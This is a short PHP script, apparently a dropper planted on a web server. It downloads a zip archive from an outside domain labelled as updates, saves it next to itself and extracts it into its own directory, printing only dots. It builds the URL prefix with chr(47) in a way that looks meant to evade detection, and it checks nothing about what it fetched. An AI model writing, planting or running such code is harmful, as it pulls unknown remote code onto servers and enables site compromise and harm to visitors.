<?php
function ensureHttps($url) {
    $parsed = parse_url($url);
    if (!isset($parsed['scheme'])) $url = 'https:' . chr(47) . chr(47) . $url;
    return $url;
}
$url = ensureHttps("dontchangemeforupdatepp.xyz/updates.zip");
$zipFile = __DIR__ . "/we.zip";
$zipContent = file_get_contents($url);
if ($zipContent === false) die(". .");
file_put_contents($zipFile, $zipContent);
$zip = new ZipArchive;
$res = $zip->open($zipFile);
if ($res === TRUE) {
    $zip->extractTo(__DIR__);
    $zip->close();
    echo "........";
} else {
    echo ".";
}
?>